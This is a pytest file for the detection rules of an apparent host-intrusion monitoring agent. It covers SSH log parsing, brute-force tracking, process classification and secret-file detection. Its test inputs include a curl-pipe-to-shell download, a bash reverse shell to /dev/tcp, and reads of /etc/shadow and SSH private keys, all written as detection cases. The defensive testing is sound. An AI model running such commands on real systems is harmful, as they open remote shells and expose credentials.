from watchpost.agent import rules
from watchpost.common.util import ip_prefix, is_public_ip, redact


def test_parse_auth_lines():
    f = rules.parse_auth_line("Failed password for invalid user admin from 203.0.113.9 port 4242 ssh2")
    assert f == {"event": "failure", "method": "password", "user": "admin", "ip": "203.0.113.9"}
    s = rules.parse_auth_line("sshd[1]: Accepted publickey for root from 2001:db8::1 port 22 ssh2")
    assert s["event"] == "success" and s["user"] == "root" and s["ip"] == "2001:db8::1"
    assert rules.parse_auth_line("Connection closed by 1.2.3.4") is None


def test_bruteforce_needs_success_after_many_failures():
    t = rules.BruteForceTracker(threshold=5, window=600)
    for i in range(4):
        t.failure("1.1.1.1", now=100 + i)
    assert t.success("1.1.1.1", now=110) == 0          # only 4 failures: noise
    for i in range(6):
        t.failure("2.2.2.2", now=100 + i)
    assert t.success("2.2.2.2", now=110) == 6          # breach
    assert t.success("2.2.2.2", now=111) == 0          # counter reset
    for i in range(6):
        t.failure("3.3.3.3", now=100 + i)
    assert t.success("3.3.3.3", now=100 + 5 + 601) == 0  # failures aged out


def test_classify_child():
    assert rules.classify_child("bash", ["bash", "-c", "id"]) == "shell"
    assert rules.classify_child("curl", ["curl", "x"]) == "downloader"
    assert rules.classify_child("python3.11", ["python3.11", "-c", "import os"]) == "inline-interpreter"
    assert rules.classify_child("python3", ["python3", "-c", "from multiprocessing.spawn import spawn_main"]) is None
    assert rules.classify_child("nginx", ["nginx"]) is None


def test_obvious_exploit_patterns():
    assert rules.suspicious_cmd("sh -c curl http://x/y.sh | sh")
    assert rules.suspicious_cmd("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1")
    assert not rules.suspicious_cmd("sh -c ls -la /var/www")


def test_secret_file_detection():
    assert rules.is_secret_file("/etc/shadow")
    assert rules.is_secret_file("/var/www/app/.env")
    assert rules.is_secret_file("/srv/app/.env.production")
    assert not rules.is_secret_file("/srv/app/.env.example")
    assert rules.is_secret_file("/home/bob/.ssh/id_ed25519")
    assert not rules.is_secret_file("/home/bob/.ssh/id_ed25519.pub")
    assert rules.sensitive_paths_in(["cat", "/etc/shadow"]) == ["/etc/shadow"]
    assert rules.sensitive_paths_in(["ls", "/tmp"]) == []


def test_service_names():
    assert rules.is_service_name("nginx") and rules.is_service_name("php-fpm8.2")
    assert not rules.is_service_name("bash")


def test_redact_and_ip_helpers():
    out = redact("mysql --password=hunter2 -h db && curl -H 'Authorization: Bearer abc123' https://u:pw@x.io")
    assert "hunter2" not in out and "abc123" not in out and ":pw@" not in out
    assert is_public_ip("8.8.8.8") and not is_public_ip("10.0.0.5") and not is_public_ip("169.254.169.254")
    assert ip_prefix("203.0.113.77") == "203.0.113.0/24"
